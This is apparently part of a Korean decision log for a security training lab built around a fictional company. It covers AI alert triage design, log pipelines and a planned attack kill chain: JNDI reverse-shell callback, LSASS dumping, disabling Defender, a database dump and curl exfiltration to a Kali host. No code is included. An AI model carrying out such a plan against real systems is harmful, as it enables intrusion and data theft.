| D-53 | AI 노드 상시 경보 트리아지 전환 (D-31 입력·운영 방식 개정) | ① **사람 수동 실행 폐기 → 상시 자동 실행**: `SKY-AI01`이 `alerts.json`·`archives.json`을 주기적으로 **증분 수집**(읽은 위치부터 이어 받기, 같은 `alertfetch`·22/TCP)하고 파이프라인을 자동 실행. 주기는 `settings.yaml` 값으로 두고 구현 실측 후 `04-ai` §2에 기록 ② **입력**: `alerts.json` = 판정 대상, `archives.json` = 판정 맥락 조회(부모 프로세스·로그온 세션·이후 연결·파일 이력). LLM은 어느 파일도 통째로 읽지 않고, 코드가 키(`processGuid`, 로그온 세션, 호스트 ±N분)로 고른 원본 줄만 받는다 ③ **검사 대상은 레벨이 아니라 새로움**: 전 레벨 경보를 (룰, 호스트, 프로세스, 계정, 경로 패턴)으로 묶고, 이미 판정한 패턴은 캐시 판정 재사용, 처음 보는 패턴만 LLM 판정(정상·의심·판단 불가 + 근거 ID). 기존 AN-01~09 사건 분석·보고서는 유지 ④ **판정 방식 = 수사관**: LLM이 읽기 전용 고정 조회 도구(`process_tree`·`logon_session`·`network_after`·`file_history`·`cross_host`·`baseline_freq`)로 추가 증거를 요청하며 반복 조사, 횟수 상한 초과 시 `판단 불가`로 사람에게 넘김. 8B 도구 호출 벤치 결과가 기준 미달이면 코드가 묶음을 만들어 1회 판정으로 대체 ⑤ **AI는 경보를 지우거나 Wazuh를 바꾸지 않는다**: 판정은 라벨만, 애매하면 `의심`. 반복 오탐은 억제 룰 **초안**만 생성 ⑥ **룰 OFF 원칙 유지**: 공격 기간(1~4단계)에는 억제 룰도 Wazuh에 적용하지 않는다(OFF 기준선·`verification-off-vs-on.md` OFF 열 보존). 억제 룰은 5단계에 탐지 룰과 함께 적용하고 5.5 재수행으로 공격 경보 유지를 검증 | 사후 1회 수동 실행(D-31), `alerts.json` 단일 입력(D-31), Wazuh level 7(또는 12) 이상만 트리아지 — 기본 탐지 룰 OFF 상태에서 공격 흔적은 level 3~5(`100090`·`100091`, 4624·4769·Sysmon 1)로 들어오고 level 15는 기준선 오탐 `92213`뿐이라 공격을 빼고 오탐만 보게 됨, LLM이 원본 로그를 직접 훑기(양 초과), 공격 전 오탐 억제 룰 적용(2단계 Temp 스크립트 드롭 은폐·OFF 기준선 오염 위험) | 사용자 확정(2026-12-07): 사람이 직접 실행하는 구조는 프로젝트 목표에 맞지 않음, 보고서 초안만으로는 로컬 LLM 구축 의의 부족. 화면 실측 24시간 Critical 63건 대부분이 `92213` `__PSScriptPolicyTest_*.ps1` 오탐(기준선 level 15 57건 전부 `92213`, `skylogis-ai` `design/alerts-docs-check.md` §4). `archives.json` 활성(`logall_json`)·`alertfetch` 읽기 권한·하루 증가량은 장비 확인 전 |
| D-54 | 파일 서버 분리 — `SKY-FS01` 신설 (D-38 보완) | `\\SKY-DC01\Finance` SMB 공유와 포털 다운로드 양식을 별도 파일 서버 `SKY-FS01`(`10.20.30.40`, Ubuntu Server 24.04, Samba)로 이전. 업무 PC(WORK)만 F-16(`445/TCP`)으로 접근 허용. 같은 서버망이라 DC↔FS01은 pfSense 미경유(호스트 방화벽 통제). VM은 노트북 A에 추가(1 vCPU/1GB/20GB). 4단계 결산 파일 경로 `\\SKY-FS01\Finance`로 변경, 5단계 랜섬 모사 대상도 동일 | DC `Finance` 공유 유지(D-38 현행) — DC에 파일과 AD가 같이 있어 DA 장악 시 즉시 접근 가능 | 사용자 확정(2026-12-08). 파일 서버 분리로 킬체인에 호스트 이동 1단계가 추가되어 포렌식 추적 포인트 증가. 노트북 A RAM 여유 충분(~13GB 사용 중/32GB) |
| D-55 | FW·Suricata 로그 송신·수신 방식 (`SKY-FW01` → `SKY-SIEM01`) | ① **`filterlog`는 `514/UDP`·RFC 5424 유지**. 5424 헤더를 Wazuh가 못 풀어 생긴 문제는 pfSense 쪽이 아니라 Wazuh `pf` decoder(`prematch`로 교체)와 룰 `87700`(`overwrite`로 `program_name` 조건 제거)을 고쳐 해결 ② **Suricata EVE는 2안**: EVE Output Type=**FILE** → pfSense `syslog-ng` → `514/TCP` → `SKY-SIEM01` `rsyslog`가 `/var/log/pfsense-suricata.log`에 헤더 없는 JSON 한 줄로 기록 → Wazuh `localfile json`. 원격 로그 범위는 **Firewall Events** 유지 ③ **Suricata ET Open 카테고리 6개 활성**(`attack_response`·`botcc`·`botcc.portgrouped`·`current_events`·`exploit`·`malware`, 경보만). `Default Rules`는 전체 활성, 팀 커스텀 룰(`skylogis-ids-ips.rules`)은 계속 OFF | ① 포맷을 BSD(RFC 3164)로 변경 — pfSense BSD 형식은 호스트명이 없어 Wazuh가 `filterlog[pid]:`를 호스트명으로 읽고 program_name이 비어 같은 문제가 남음 ② EVE→syslog 1안 — `Firewall Events`로는 Suricata(LOCAL1)가 전달되지 않고, `Everything`은 pfSense 시스템 로그까지 SIEM으로 보내며, 5424 헤더가 JSON 앞에 붙어 Wazuh JSON decoder가 읽지 못함 ③ ET Open만 내려받고 카테고리를 고르지 않은 상태(구축 상태가 `onprem-pfsense-suricata.md` §5 "ET Open 활성"과 불일치) | 사용자 확정(2026-12-08): ① "syslog로 진행" ② "정석으로 가" ③ "켜는 쪽으로". 실측 근거와 문제·해결 표는 `onprem-pfsense-suricata.md` §6.2, Wazuh 쪽 변경은 `onprem-wazuh-siem.md` §3.1. ③의 카테고리 목록은 시나리오(C2·exploit·공격 응답)와 트리아지 처리량(시간당 ~200건)을 기준으로 제안·수용한 값이며 R-NET 확인 대기. 켠 시각 이후 경보량은 관찰 중 |

| D-56 | S-08 완화 — 랜섬웨어 모사 XOR 가역 암호화 허용 | 랜섬웨어 모사 대상은 실습용 더미 파일로 한정한다. XOR 등 단순 가역 암호화는 허용하되, 복호화 키를 `05-restore-extensions.ps1`에 포함하여 즉시 원복 가능하게 한다 | 확장자 변경만 허용, 실제 암호화 금지 (기존 S-08) | 사용자 확정(2026-12-09). 더미 파일 대상이고 복호화 키를 원복 스크립트에 포함하므로 복구 불능 위험 없음 |
| D-57 | AI 서버를 로컬 oMLX 서버로 대체 (D-14·D-31·D-53 대체) | `SKY-AI01`은 메모리 32GB 서버의 로컬 `oMLX`(모델 Qwen4)로 대체한다. 호스트명 `SKY-AI01`·`10.20.40.20`은 기존과 동일하게 유지한다. 노트북 C는 AI 노드에서 제외한다. 입력은 Wazuh `archives.json` 원본 로그(Vector 전송)이고 Wazuh 룰 판정(위험도·설명)은 쓰지 않는다. 처리는 도착 1분 창 → 정규화 → 분할·패킹 → 모델 → 사건 카드 → 한국어 번역·요약이다. 원칙은 ① 원본을 거르지 않는다 ② SIEM 룰 미사용 ③ 판정 규칙을 코드에 심지 않는다 ④ 코드는 운반만, 판단은 AI. 외부 클라우드 AI는 쓰지 않고 경보 삭제·Wazuh 변경은 하지 않는다(D-53 ⑤·⑥ 유지). D-14·D-31·D-53의 노트북 C·Ollama·트리아지 큐 구조는 이력으로 남긴다 | 노트북 C Ollama 상시 트리아지(D-14·D-31·D-53), 4단계 파이프라인안(코드 정리→1건 AI 가공→흐름 묶기→흐름 분석) | 사용자 확정(2026-12-17). 호스트명·IP는 기존과 동일, 노트북 C는 새 AI 서버로 대체. 상세 `04-ai/ai-server-live-analysis.md`. 연결은 노트북 C와 같은 유선(관제망 직결), IP는 노트북 C 때 그대로, OS 계정 `gu`, 시간 동기화는 따로 정하지 않음. 구축 중 임시 원격 접속 경로는 구축 후 제거하고 Wi-Fi 연결을 끊음. 호스트 방화벽은 아직 설정하지 않았고, 설정할 때 출발지는 `10.20.40.10`(`SKY-SIEM01`)만 허용한다(사용자 확정 2026-12-17). AI-1~3 모듈과 Streamlit 보고서 내려받기는 현행 구조에 없으므로 이전 구조 기록으로 처리한다(사용자 확정 2026-12-17) |
| D-58 | 코드 레포 구성 — 조직 안 파트별 레포 (D-37·D-41 대체) | 코드 레포는 하나로 합치지 않고 `skylogis-project` 조직 안에 파트별로 둔다. `skylogis-ai`(AI 파트), `skylogis-cloud`(`infra/cloud/terraform/`·`infra/cloud/bootstrap/`·`infra/cloud/vulnerable/`), `skylogis-web`(`infra/cloud/portal/`, 배송 포털). `skylogis-ai`의 코드 경로는 D-57 AI 서버 전환 후 실제 구조(`app/`·`board/` 등)를 따른다. D-37·D-41 행은 이력으로 남긴다 | 마지막에 통합 레포 하나로 합치기(D-37), `skylogis-ai` 코드 경로 `ai/`(D-41) | 사용자 확정(2026-12-20) |
| D-59 | 최종 제출·발표 일정 | 산출물 7종 최종 제출과 최종 발표를 모두 **12/28**로 한다. WBS M6·6.3~6.8 최종 마감, `deliverables-checklist.md` 마감 열을 이 날짜로 맞춘다 | 최종 제출 12/24(`wbs-schedule.md` M6·6.x, `deliverables-checklist.md`) | 사용자 확정(2026-12-20) |
| D-60 | 용어 통일 — AI 출력 단위 이름 | AI 출력 단위를 "티켓"으로, `/incident` 상세 화면을 "티켓 상세 분석"으로 부른다(발표 자료와 맞춤). 과거 결정 행·피드백 원문·인용은 원래 표현을 유지한다 | "사건 카드", "사건 집중 분석" | 사용자 확정(2026-12-21) |

## 2. 미정 사항 (O-xx) — 담당자 확정 필요

```mermaid
stateDiagram-v2
  state "O-xx 미정" as Open
  state "D-xx 확정" as Decided
  state "소유 문서 반영" as Applied
  [*] --> Open: 값을 정할 근거 없음
  Open --> Decided: 담당자 확정
  Decided --> Applied: 값 기입 · 미정 표시 제거
  Applied --> [*]
  Applied --> Decided: 재결정 시 새 D 항목
```

| ID | 항목 | 담당 | 후보안 | 영향 문서 | 상태 |
| --- | --- | --- | --- | --- | --- |
| O-01 | 2단계 피싱 메일 전달 경로 (외부 Kali → `SKY-DC01` hMailServer SMTP) | R-ATK | ① 장악한 웹 EC2 경유 + `OPT_WG` `10.30.20.10→10.20.30.10:25` 허용(포털 알림 메일 업무로 정당화) ② `SKY-FW01` WAN 25 포트포워딩(계획서 v2.0 10장 'WAN 직접 노출 금지'와 충돌) ③ 업무망 내부 발송 모사 | `02-attack/stage2`, `01-infra/onprem-pfsense-suricata` | 종결 → D-36 |
| O-02 | 5단계 고객정보 덤프 경로 (DA 장악 후 `shipment_recipients` 접근) | R-ATK | ① DC의 `svc_backup` 백업 예약작업에 DB 백업 계정 평문 → 서버망에서 3306 직접 덤프 ② `SKY-API01`의 `customer_api` 자격증명 탈취 ③ `SKY-DB01` OS 접근 후 로컬 관리자 덤프 | `02-attack/stage5`, `01-infra/onprem-servers-dc-db-api` | 종결 → D-39 |
| O-03 | 피싱 수신 직원 (`SKY-PC01` 사용자) | R-ATK | — | `accounts-registry`, `stage2` | 종결 → D-33 |
| O-04 | 업무 PC에서 LSASS 덤프에 필요한 로컬 관리자 권한 확보 경로 | R-ATK + R-WIN | ① `GG_ITOps`(→ `EMP-011`)가 PC 로컬 Administrators ② 수신 직원에게 로컬 관리자 부여(설정 미흡) ③ IT 관리자 도메인 세션 잔존 | `stage3`, `onprem-workstation-sky-pc01` | 종결 → D-35 |
| O-05 | 모기업 제출 결산 파일 위치·제출 경로 | R-ATK | ① `\\SKY-DC01\Finance` 공유 폴더 ② `SKY-PC01` 로컬 ③ 메일 첨부 발송 모사 | `stage4`, `integrity-wateringhole` | 종결 → D-38 |
| O-06 | 1단계 JNDI 콜백(LDAP 1389·HTTP·리버스셸) 수신 경로 — Kali가 교육장 NAT 뒤에 있음 | R-ATK + R-AWS | — | `stage1`, `cloud-aws-web-dmz` | 종결 → D-32 |
| O-07 | 5단계 유출 채널 (`nc` / `curl` / DNS 터널링) 출발 호스트·도착지 | R-ATK | O-02 결정에 종속 | `stage5`, `suricata-wazuh-rules` | 종결 → D-40 |
| O-08 | `SKY-PC01`·`SKY-DC01` Microsoft Defender 상태 | R-WIN | — | `onprem-workstation-sky-pc01`, `stage2~3` | 종결 → D-34 |
| O-09 | 노트북 C 사양 및 로컬 LLM 모델 | R-AI | 사양 확인 후 7B~14B 양자화 모델 선정 | `04-ai` | 종결 → D-31 |
| O-10 | 팀원 3명 이름·역할 배정 | 팀 | `wbs-schedule.md` §1 담당자 열 | `wbs-schedule` | 종결 → D-30 |
| O-11 | AI 수집 계정 분리 — 현재 Wazuh VM 관리자 계정 `skysiem`(sudo 가능, 비밀번호 인증)을 `SKY-AI01`의 `alerts.json` 수집에 겸용 | R-SIEM (확정 R-PM) | ① 전용 읽기 계정 신설(`wazuh` 그룹만, sudo 없음) + SSH 키 인증 ② `skysiem` 유지 + SSH 키 인증으로만 전환 ③ 현 상태 유지(실습 기간 한정 위험 수용, 보고서에 잔여 위험 기록) | `accounts-registry` §4, `onprem-wazuh-siem` §6 | 종결 → D-44 |

## 3. 참조 문서 개정 필요 목록

아래 원본 문서는 각 담당자가 위 결정에 맞춰 갱신한다. 갱신 전까지는 이 대장이 우선한다.

| 참조 문서 | 개정할 내용 | 관련 결정 |
| --- | --- | --- |
| 웹서버 설계서 V1.2 | `sky_portal_app`→`webapp_user`, 스키마 SQL을 DB 명세서로 교체, 운송장 형식·정규식, 다운로드 파일명, §6.2 DB 최소권한 범위, `/api/customer` 연동 | D-06~D-09, D-23 |
| 클라우드 세부계획서·테라폼 설계서 V1.2 | 관제망 SOC 표기 `Wazuh Server`→`SKY-SIEM01`, AI 서버(`10.20.40.20`) 리턴 경로 영향 없음 확인, `OPT_WG` 5000 허용 추가 | D-10, D-23 |
| 온프레미스 환경 구축 계획 | `SKY-PC01` 부서(경영지원팀), `svc_wms` 역할, 기준 운송장 `SL-202612-000003`, B 호스트 주소 `.202`, API 서버·AI 서버 추가 | D-04, D-05, D-08, D-15 |
| AD 계정·그룹 구성 기록 | 부서 인원 6·3·3·5·3, 경영지원팀 그룹 `GG_Finance` 추가, 시나리오 계정 활성화, 명부 재적용 | D-11, D-12 |
| 기업 프로파일 | 도메인, VPN, 호스트명, 피싱 미끼, 서비스 계정 | D-01~D-05, D-10 |
| 구 공격 시나리오 | 계획서 v2.0 5단계 킬체인으로 대체 (DB 서버 OS 전환 경로는 O-02 후보로만 유지) | D-03, D-05 |
| API 서버 설계 | `customers`→`shipment_recipients`, 5000/TCP 허용 위치는 `OPT_WG` | D-07, D-23 |
| Wazuh 로그 저장 형식 | 예시 계정 `ops`·`svc_wms`는 설명용임을 명시, 업무 PC IP `10.20.20.10` | D-05, D-13 |
| 코드 레포 구조(전체 구조) | 폴더명 `infra/onprem/soc-wazuh/sky-wazuh/`는 경로명으로만 유지(호스트명은 `SKY-SIEM01`). `ai/` 하위에 `SKY-AI01` 배포 스크립트 위치 추가 검토 | D-10, D-14, D-41 |

## 4. 변경 이력

| 날짜 | 변경 | 작성 |
| --- | --- | --- |
| 2026-12-05 | 최초 작성: 계획서 v2.0 대비 참조 문서 정합성 판정, 미정 사항 10건 등록 | 문서 담당 |
| 2026-12-05 | D-26 문서 체계 전환: 우선순위 규칙을 "값의 소유 문서" 방식으로 변경 | 문서 담당 |
| 2026-12-05 | D-27 S-06 문구 명확화, D-28 AGENTS 정본화·CLAUDE.md·AI 커밋 권한, O 표에 상태 열 추가 | 문서 담당 |
| 2026-12-05 | D-29 Claude Code·Gemini CLI·Codex 공통 규칙 적용 (`GEMINI.md` 추가) | 문서 담당 |
| 2026-12-05 | D-30 팀 역할 재설계(O-10 종결), D-31 AI 노드 설계 반영(O-09 종결, 원본 05·06·07 문서 반영) | R-DOC |
| 2026-12-05 | D-32 C2 EC2 콜백 경로 확정(O-06 종결): 전용 `skylogis-c2-ec2` + SSH 리버스 터널 | R-DOC |
| 2026-12-05 | D-33 피싱 수신 직원 확정(O-03 종결): `EMP-014` 강현우 | R-DOC |
| 2026-12-05 | D-34 Defender 실시간 보호 끔 확정(O-08 종결): GPO `DisableRealtimeMonitoring` | R-DOC |
| 2026-12-05 | D-35 LSASS 로컬 관리자 경로 확정(O-04 종결): `GG_ITOps` → 로컬 Administrators + 크랙한 `EMP-011` | R-DOC |
| 2026-12-05 | D-36 피싱 메일 전달 경로 확정(O-01 종결): 웹 EC2 경유 `swaks` + `OPT_WG` G3-1 25/TCP | R-DOC |
| 2026-12-05 | D-37 코드 레포 운영 방식 확정: 파트별 개인 레포 + 최종 경로 선배치, 클라우드는 `infra/cloud/{terraform,bootstrap,portal}/` | R-DOC |
| 2026-12-05 | D-38 결산 파일 위치 확정(O-05 종결): `\\SKY-DC01\Finance` SMB 공유 | R-DOC |
| 2026-12-05 | D-39 DB 덤프 경로 확정(O-02 종결): DC `svc_backup` 예약작업 평문 `backup_admin` → `SKY-DB01:3306` 직접 덤프 | R-DOC |
| 2026-12-05 | D-40 유출 채널 확정(O-07 종결): `SKY-DC01`에서 `curl` HTTP 전송 → Kali 수신 서버 | R-DOC |
| 2026-12-07 | D-41 AI 코드 레포 확정: 개인 레포 `skylogis-ai`, 코드 경로 `ai/` | R-DOC |
| 2026-12-07 | D-42 클라우드 상시 가동 확정: 12/28까지 중지·destroy 없이 apply로만 변경 | R-AWS |
| 2026-12-07 | D-43 C2 EC2 상시 가동 확정: D-32의 공격일 기동·즉시 terminate 대체 | R-AWS |
| 2026-12-07 | D-44 AI 수집 전용 계정 `alertfetch` 확정(O-11 종결): `wazuh` 그룹만, sudo 없음, SSH 키 인증 | R-PM |
| 2026-12-07 | D-45 5단계 `X-Api-Version` 허용값 확정: 헤더 없음 또는 `v1` | R-AWS |
| 2026-12-07 | D-46 `SKY-AI01` 개발 중 유선·Wi-Fi 동시 연결 + 상시 UFW 운영 확정 | R-AI |
| 2026-12-07 | D-47 파트너 포털 로그인(`partner_accounts`)·담당자 뷰(`v_partner_manager`) 확정, `employees` 권한은 회수 누락 취약점으로 유지 | R-AWS |
| 2026-12-07 | D-48 AI 파이프라인 2모델 역할 분리(`skylogis-gemma4:e4b` 16K + `skylogis-exaone:7.8b` 8K, 옵션 `skylogis-fsec:8b`) 및 결정론적 경계(`decode.py`·타임테이블·`chars_per_token=2.2`) 확정 | R-AI |
| 2026-12-07 | D-49 AI 보고서·검증·보안 세부 규칙(U-03, U-06~U-09, `mode=real` 온라인 차단 가드, `review.duckdb` 물리 분리 및 `confirmed` 3중 검증) 확정 | R-AI |
| 2026-12-07 | D-50 AI 보고서 출력 MD·HTML 2종, 파일명 `skylogis-ai-report` 확정(D-49 ④ PDF 대체) | R-AI |
| 2026-12-07 | D-51 AI `mode=real` 온라인 실행 차단 해제, 네트워크 상태 기록·경고로 대체(D-49 ⑥ 대체) | R-AI |
| 2026-12-07 | D-52 `partner_accounts`를 API 서버 전용 계정(`partner_api`)으로 격리, `webapp_user` 직접 접근 회수 — 고객 PII/`customer_api` 패턴과 동일 (D-47 ⑤ 대체) | R-AWS |
| 2026-12-07 | D-53 AI 노드 상시 경보 트리아지 전환: 자동 증분 수집, `archives.json` 맥락 조회, 새 패턴 기준 LLM 판정(수사관 방식), 공격 기간 Wazuh 무변경 | R-AI |
| 2026-12-08 | D-55 FW·Suricata 로그 송신·수신 방식 확정: `filterlog` RFC 5424 유지(Wazuh decoder·룰 수정), Suricata EVE 2안(`syslog-ng` → `514/TCP` → `rsyslog` → `localfile json`), ET Open 카테고리 6개 활성 | R-DOC |
| 2026-12-17 | D-57 AI 서버를 로컬 `oMLX` 서버로 대체, `SKY-AI01` 호스트명·`10.20.40.20` 유지, 노트북 C는 AI 노드에서 제외, `archives.json` 원본 기반 창 단위 사건 카드 구조로 전환(D-14·D-31·D-53 대체) | R-AI |
| 2026-12-20 | D-58 코드 레포를 `skylogis-project` 조직 안 파트별 레포(`skylogis-ai`·`skylogis-cloud`·`skylogis-web`)로 확정, 통합 레포 합치기 폐기(D-37·D-41 대체) | R-DOC |
| 2026-12-20 | D-59 최종 제출·발표를 12/28로 확정(이전 최종 제출 12/24) | R-DOC |
| 2026-12-21 | D-60 용어 통일: "사건 카드" → "티켓", "사건 집중 분석" → "티켓 상세 분석"(발표 자료와 맞춤) | R-DOC |
